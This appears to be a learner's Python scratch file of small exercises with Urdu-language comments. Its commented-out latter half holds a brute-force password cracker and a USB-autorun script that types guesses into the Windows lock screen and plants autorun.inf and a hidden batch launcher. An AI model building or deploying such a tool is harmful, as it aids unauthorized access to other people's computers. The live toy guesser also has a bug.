# import pyjokes
# jokes = pyjokes.get_joke() #this take joke from pyjokes module
# print(jokes)
# print("This is a joke from the pyjokes module.")
# print("This code is running from module.py")

# MULTILINE COMMENT
# """
# This is my multiline comment.
# It can span multiple lines."""

# Single line comment

# import os
# directory_path = "/"
# content = os.listdir(directory_path)  # List all files and directories in the root directory
# if not content:
#     print("The directory is empty.") #check content of the directory
# else:
#     print("The directory is not empty.")
# for item in content:
#     print(item)  # Print each item in the root directory


#User input example
# number1 = float(input("Enter a number: "))
# number2 = float(input("Enter another number: "))
# sub_total = number1 + number2
# print("The sun of the two numbers is:", sub_total)

#user input example 
# Number = int(input("Enter a number: "))
# if Number % 2 == 0:
#     print("The number is even.")
# else:
#     print("The numeber is odd.")

#todo list example
# tasks = []
# while True:
#     task = input("Enter a task (or 'done' to finish): ") #input from user
#     if task.lower() == 'done':
#         break #break when user types done
#     else:
#         tasks.append(task) #append adds the task to the list
# print("Your task for today is: ")
# for i, task in enumerate(tasks, start=1): # enumerate starts counting from 1
#     print(f"{i}.{task}")

# user_name = "Ibadulhuq"
# password = "1234"
# Enter_user_name = input("Enter your username: ")  # Input from user
# Enter_user_password = input("Enter your password: ")  # Input your password
# if Enter_user_name == user_name and Enter_user_password == password:
#     print("Login successful!")
# else: 
#     print("Login failed! Please check your username and password.")

#Password cracking software example
# import time
# import ctypes #Pop up message box appear
# import itertools 

# def show_popup(title,message):
#     ctypes.windll.user32.MessageBox(0, message, "Password Cracker", title, 1)
# def try_password(password):
#     """Ye woh function hai jo actually password check karega"""
#     # Yahan aap system login ya encryption check ka real code dalenge
#     # For demonstration hum ek dummy check karenge
#     REAL_PASSWORD = "Secret1234"  # Yeh aapka asli password hai
#     return password == REAL_PASSWORD
# def crack_unknown_password(max_length=10):
#     """Unknown password crack karne ka main function"""
#     print("Password cracking shuru...\n")
#     #sub posssible characters
#     chars = (
#         "abcdefghijklmnopqrstuvwxyz" +
#         "ABCDEFGHIJKLMNOPQRSTUVWXYZ" +
#         "0123456789" +
#         "!@#$%^&*()-_=+[]{}|;:,.<>?/"  # Special characters
#     )
#     #length se lekar max_length tak ke passwords try karna
#     for length in range(1, max_length +1):
#         print(f"Trying passwords of length {length}...")

#         #Har possible combination ko try karna
#         for guess in itertools.product(chars, repeat=length): #for loop for all possible combinations
#             password= ''.join(guess) #password join karna jo sahi combination hai
#             print(f"Trying:{password}",end="\r")

#             if try_password(password): 
#                 print("\n\n PASSWORD mil gaya")
#                 show_popup("Success",f"Pasword cracked: {password}")
#                 return password
#             time.sleep(0.01)
#     print("\n❌ Password crack nahi ho paya")
#     show_popup("Fail",f"{max_length} character tak try karey ga")
#     return None
# if __name__ == "__main__":
#     #USE CONNECT HONEY PER AUTO RUN
#     print("USB Password Cracker - Auto Running...")
#     # Max password length try karega (8 default)
#     cracked = crack_unknown_password(max_length=10)
#     if cracked:
#         print(f"Cracked Password: {cracked}")





from random import *
import os
u_pwd = input("Enter your password: ")  # Input from user
pwd = ['a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'i', 'j', 'k', 'l', 'm', 'n', 
       'o', 'p', 'q', 'r', 's', 't', 'u', 'v', 
       'w', 'x', 'y', 'z','1','2','3','4','5'
       ,'6','7','8','9','0']
pw = []
while(pw!= u_pwd):
    pw = ""
    for letter in range(len(u_pwd)):
        guess_pwd = pwd[randint(0,17)]
        pw=str(guess_pwd) + str(pw)
        print(pw, end="\r")  # Print the guessed password
        print("CRACKING PASSWORD...")
        os.system("cls")
print("YOUR PASSWORD IS: ", pw)






# import time
# import ctypes
# import itertools
# import os
# import sys
# from threading import Thread
# import pyautogui
# import win32gui, win32con

# def is_admin():
#     try:
#         return ctypes.windll.shell32.IsUserAnAdmin()
#     except:
#         return False

# def show_popup(title, message):
#     ctypes.windll.user32.MessageBoxW(0, message, title, 0x40 | 0x1)

# def unlock_windows(password):
#     """Windows lock screen par password auto-type karega"""
#     try:
#         # Lock screen par focus lane ke liye
#         time.sleep(3)
#         pyautogui.write(password, interval=0.1)
#         pyautogui.press('enter')
#         return True
#     except Exception as e:
#         print(f"Error: {e}")
#         return False

# def try_password(password):
#     """Real-world check: Agar password sahi hai toh unlock ho jayega"""
#     if unlock_windows(password):
#         # Check karega ke desktop khula ya nahi
#         time.sleep(5)
#         desktop_window = win32gui.GetWindowText(win32gui.GetForegroundWindow())
#         if "Desktop" in desktop_window or "File Explorer" in desktop_window:
#             print(f"[SUCCESS] Password Cracked: {password}")
#             show_popup("Success", f"Password Found: {password}")
#             return True
#     return False

# def crack_password(max_length=8):
#     """Password crack karne ka main logic"""
#     print("[+] Starting Password Cracker...")
    
#     # Sabse pehle common passwords try karega
#     common_passwords = [
#         "password", "123456", "qwerty", "admin", "welcome",
#         "12345678", "123456789", "password1", "12345", "iloveyou"
#     ]
    
#     for pwd in common_passwords:
#         print(f"[TRYING] {pwd}")
#         if try_password(pwd):
#             return pwd
    
#     # Agar common passwords nahi chala, toh brute-force karega
#     chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*"
    
#     for length in range(1, max_length + 1):
#         print(f"\n[!] Trying {length}-character passwords...")
        
#         for guess in itertools.product(chars, repeat=length):
#             password = ''.join(guess)
#             print(f"[TRYING] {password}", end="\r")
            
#             if try_password(password):
#                 return password
            
#             time.sleep(0.1)  # Thoda delay taake system hang na ho
    
#     print("\n[FAILED] Password not found!")
#     show_popup("Failed", "Could not crack the password.")
#     return None

# def create_autorun():
#     """USB lagte hi auto-run karne ke liye"""
#     with open("autorun.inf", "w") as f:
#         f.write("[AutoRun]\n")
#         f.write("action=Run Password Recovery\n")
#         f.write("open=start_passcracker.bat\n")

# def create_batch_file():
#     """Python script ko background mein run karne ke liye"""
#     with open("start_passcracker.bat", "w") as f:
#         f.write("@echo off\n")
#         f.write("pythonw.exe password_cracker.py\n")

# if __name__ == "__main__":
#     if not is_admin():
#         show_popup("Error", "Run as Administrator!")
#         sys.exit(1)
    
#     # Autorun files banayega
#     if not os.path.exists("autorun.inf"):
#         create_autorun()
#     if not os.path.exists("start_passcracker.bat"):
#         create_batch_file()
    
#     print("[!] USB Password Cracker Running...")
#     cracked_password = crack_password(max_length=8)
    
#     if cracked_password:
#         print(f"[SUCCESS] Password Found: {cracked_password}")
#     else:
#         print("[FAILED] Could not crack the password.")